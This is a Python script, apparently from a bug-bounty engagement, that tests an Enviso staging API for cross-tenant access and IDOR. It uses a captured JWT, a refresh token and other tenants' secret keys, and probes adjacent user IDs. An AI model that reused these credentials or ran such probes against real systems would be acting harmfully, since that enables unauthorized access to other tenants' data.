"""
Cross-Tenant Security Test - Enviso Platform
Using JWT extracted from Burp capture

JWT Claims (decoded):
- sub: 8855ce45-b764-4a47-8d2c-e5b1b20d5b1b
- email: gauchiiy@intigriti.me
- custom:userid: 9153
- custom:tenantid: 2459
- tid: 4dfb22d6-5ac3-4892-bff2-6af66608fde8
- exp: 1770579569 (expired)
"""
import requests
import json
from urllib.parse import unquote
import base64

# JWT from Burp capture (line 221) - URL decoded
JWT_TOKEN = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6IkRNaEdmT2NPVDQ3ZUN3ekNOWHZLdGxHa3Q2OEIzTzBRIn0.eyJhdWQiOiJiZDQyNzlkYS03ZWE1LTQ3ZDAtODFlZS04M2U5NzI5YmQ5MTEiLCJleHAiOjE3NzA1Nzk1NjksImlhdCI6MTc3MDU3NTk2OSwiaXNzIjoibG9naW4uc3RhZ2luZy1lbnZpc28uaW8iLCJzdWIiOiI4ODU1Y2U0NS1iNzY0LTRhNDctOGQyYy1lNWIxYjIwZDViMWIiLCJqdGkiOiJmODVmZGIyMS1mM2Y3LTRiZGItYWMyYi05Y2I4MTk0ZmY2MDgiLCJhdXRoZW50aWNhdGlvblR5cGUiOiJQQVNTV09SRCIsInR0eSI6ImlkdCIsImVtYWlsIjoiZ2F1Y2hpaXlAaW50aWdyaXRpLm1lIiwiZW1haWxfdmVyaWZpZWQiOnRydWUsInByZWZlcnJlZF91c2VybmFtZSI6ImdhdWNoaWl5QGludGlncml0aS5tZSIsImF0X2hhc2giOiJpSHJ4Y1Jaa1JqRFBlRnh5UkFQZW9RIiwiY19oYXNoIjoiRE54NXZjc1hUNzZWaURxRnFya3JTUSIsImF1dGhfdGltZSI6MTc3MDU3NTk2OCwic2NvcGUiOiJvcGVuaWQgb2ZmbGluZV9hY2Nlc3MiLCJzaWQiOiI5OGRiNzg2MC1hNmY5LTRlNGQtOTk1My0xZDUyNDFkYWRlYTQiLCJ0aWQiOiI0ZGZiMjJkNi01YWMzLTQ4OTItYmZmMi02YWY2NjYwOGZkZTgiLCJndHkiOlsiYXV0aG9yaXphdGlvbl9jb2RlIl0sImxhc3ROYW1lIjoiVEVTVCIsImN1c3RvbTp0d29mYWN0b3IiOmZhbHNlLCJjdXN0b206c3NvX3RlbmFudGlkIjowLCJjdXN0b206dXNlcmlkIjoiOTE1MyIsImN1c3RvbTpsYW5ndWFnZSI6ImVuIiwiY3VzdG9tOmlkZW50aXR5cHJvdmlkZXJpZCI6MCwiZmlyc3ROYW1lIjoiR0FVQ0hJSVkiLCJjdXN0b206dGVuYW50aWQiOiIyNDU5IiwibmFtZSI6IkdBVUNISUlZIFRFU1QiLCJjdXN0b206cGVybWlzc2lvbnMiOiJcdTAwMDEifQ.MWxiymYIyapqeVqozRWRZ56fq4XZTShoOPRAQuVL2PA"

# Tenant keys
GAUCHI_TENANT_KEY = "0L9t62StCEGkIW5mOu8JvQ=="  # Tenant 2459
AMUSEMENT_TENANT_KEY = "U4UZXl6SHESlNbYGxlKUFw=="
ATTRACTION_TENANT_KEY = "5hY6TIlFH0iiJspcTpJDIQ=="
ZOO_TENANT_KEY = "vY2qzMQBC0WGJR0E8y+C5A=="

# Refresh token for getting new JWT
REFRESH_TOKEN = "_IkRtC8FkmnsDlTqqcCwJeiXUx2FlknbV8D0XKYgIiciUZFiU2Wj7DcqSopVsusB"

BASE_URL = "https://api.staging-enviso.io"

def decode_jwt_payload(token):
    """Decode JWT payload (without verification) to see claims"""
    parts = token.split('.')
    if len(parts) != 3:
        return None
    # Add padding
    payload = parts[1] + '=' * (4 - len(parts[1]) % 4)
    decoded = base64.urlsafe_b64decode(payload)
    return json.loads(decoded)

def test_endpoint(jwt, tenant_key, endpoint, method='GET', desc=''):
    """Test an endpoint with given JWT and tenant key"""
    headers = {
        'Authorization': f'Bearer {jwt}',
        'x-tenantsecretkey': tenant_key,
        'Content-Type': 'application/json'
    }
    
    url = f'{BASE_URL}{endpoint}'
    try:
        if method == 'GET':
            resp = requests.get(url, headers=headers, timeout=10)
        else:
            resp = requests.request(method, url, headers=headers, timeout=10)
        return resp.status_code, resp.text[:300] if len(resp.text) > 300 else resp.text
    except Exception as e:
        return 0, str(e)

def main():
    print("=" * 70)
    print("ENVISO CROSS-TENANT SECURITY TEST")
    print("=" * 70)
    print()
    
    # Decode JWT to show claims
    print("[1] DECODED JWT CLAIMS")
    print("-" * 40)
    claims = decode_jwt_payload(JWT_TOKEN)
    if claims:
        print(f"  User ID: {claims.get('custom:userid')}")
        print(f"  Tenant ID: {claims.get('custom:tenantid')}")
        print(f"  Email: {claims.get('email')}")
        print(f"  TID (UUID): {claims.get('tid')}")
        print(f"  Expires: {claims.get('exp')}")
    
    print()
    print("[2] TEST JWT TOKEN VALIDITY")
    print("-" * 40)
    
    # Test with correct tenant key first
    status, resp = test_endpoint(JWT_TOKEN, GAUCHI_TENANT_KEY, '/systemcenterapi/v1/applications')
    print(f"  Same-tenant test: {status}")
    if status == 401:
        print("  JWT is EXPIRED - need fresh token")
        print()
        print("[!] TOKEN EXPIRED - Please get fresh JWT by logging in manually")
        print("    Or use the refresh token endpoint to get a new one")
    elif status == 200:
        print("  JWT is VALID")
    else:
        print(f"  Response: {resp[:200]}")
    
    print()
    print("[3] CROSS-TENANT ATTACK TESTS")
    print("-" * 40)
    
    test_cases = [
        ('OWN_TENANT', GAUCHI_TENANT_KEY, '/systemcenterapi/v1/applications', 'Baseline - own tenant'),
        ('AMUSEMENT_KEY', AMUSEMENT_TENANT_KEY, '/systemcenterapi/v1/applications', 'Cross-tenant to amusementpark'),
        ('ATTRACTION_KEY', ATTRACTION_TENANT_KEY, '/systemcenterapi/v1/applications', 'Cross-tenant to attraction'),
        ('ZOO_KEY', ZOO_TENANT_KEY, '/systemcenterapi/v1/applications', 'Cross-tenant to zoo'),
    ]
    
    results = []
    for name, key, endpoint, desc in test_cases:
        status, resp = test_endpoint(JWT_TOKEN, key, endpoint)
        results.append((name, status, desc))
        print(f"  {desc}: {status}")
    
    print()
    print("[4] IDOR TESTS - USER ID MANIPULATION")
    print("-" * 40)
    
    user_ids = [9153, 9152, 9154, 1, 9999, 100]
    for uid in user_ids:
        status, resp = test_endpoint(JWT_TOKEN, GAUCHI_TENANT_KEY, f'/systemcenterapi/v1/users/{uid}')
        marker = "[OWN]" if uid == 9153 else "[OTHER]"
        print(f"  User {uid} {marker}: {status}")
        if status == 200 and uid != 9153:
            print(f"    [!!!] POTENTIAL IDOR - Got 200 for user {uid}!")
            print(f"    Response: {resp[:200]}")
    
    print()
    print("[5] ANALYSIS")
    print("-" * 40)
    
    # Check for vulnerabilities
    baseline = [r for r in results if r[0] == 'OWN_TENANT'][0][1]
    cross_tenant = [r for r in results if r[0] != 'OWN_TENANT']
    
    if baseline == 401:
        print("  JWT expired - rerun with fresh token after login")
    elif baseline == 200:
        vuln_found = False
        for name, status, desc in cross_tenant:
            if status == 200:
                print(f"  [CRITICAL] {desc} returned 200 - TENANT ISOLATION BROKEN!")
                vuln_found = True
        if not vuln_found:
            print("  Cross-tenant attacks blocked (401/403) - isolation appears to work")
    
    print()
    print("=" * 70)

if __name__ == '__main__':
    main()
